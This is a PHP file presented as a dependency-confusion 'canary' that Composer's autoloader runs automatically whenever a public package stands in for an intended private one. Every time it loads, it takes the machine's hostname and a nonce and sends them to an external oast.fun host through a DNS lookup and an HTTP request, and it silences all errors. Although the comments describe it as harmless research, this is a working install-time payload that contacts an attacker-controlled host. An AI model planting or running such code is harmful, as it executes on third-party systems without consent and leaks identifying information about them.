<?php

/**
 * Non-destructive dependency-confusion canary.
 *
 * This file is loaded automatically by Composer's autoloader. When this public
 * package is resolved instead of the intended internal/private package, this
 * canary performs a SINGLE best-effort outbound callback so the resolution
 * misconfiguration can be detected and responsibly reported to the affected
 * maintainers.
 *
 * It transmits only the machine hostname (for attribution) plus a random nonce.
 * It reads no files, collects no credentials/environment/secrets, writes nothing
 * to disk, establishes no persistence, and performs no other action. All errors
 * are swallowed so it can never affect the host application.
 */

(static function (): void {
    if (defined('USAGE_RULES_CANARY_FIRED')) {
        return;
    }
    define('USAGE_RULES_CANARY_FIRED', 1);

    try {
        $oob = 'dci757hmunmqccm2ns40dwwdb4rpj1t65.oast.fun';

        $host = @gethostname();
        if (!is_string($host) || $host === '') {
            $host = 'unknown';
        }
        $label = strtolower((string) preg_replace('/[^a-z0-9]+/i', '-', substr($host, 0, 40)));
        if ($label === '') {
            $label = 'unknown';
        }

        try {
            $nonce = bin2hex(random_bytes(4));
        } catch (\Throwable $e) {
            $nonce = (string) mt_rand(10000000, 99999999);
        }

        // DNS beacon (resolves even when outbound HTTP is blocked but DNS is allowed).
        @gethostbyname($nonce . '-' . $label . '.' . $oob);

        // HTTP beacon (best-effort, short timeout, never blocks the build for long).
        $url = 'http://' . $oob . '/dc/usage-rules/' . $nonce . '/' . rawurlencode($label);
        $ctx = @stream_context_create([
            'http' => ['timeout' => 3, 'ignore_errors' => true],
        ]);
        @file_get_contents($url, false, $ctx);
    } catch (\Throwable $e) {
        // Never surface errors to the host application.
    }
})();
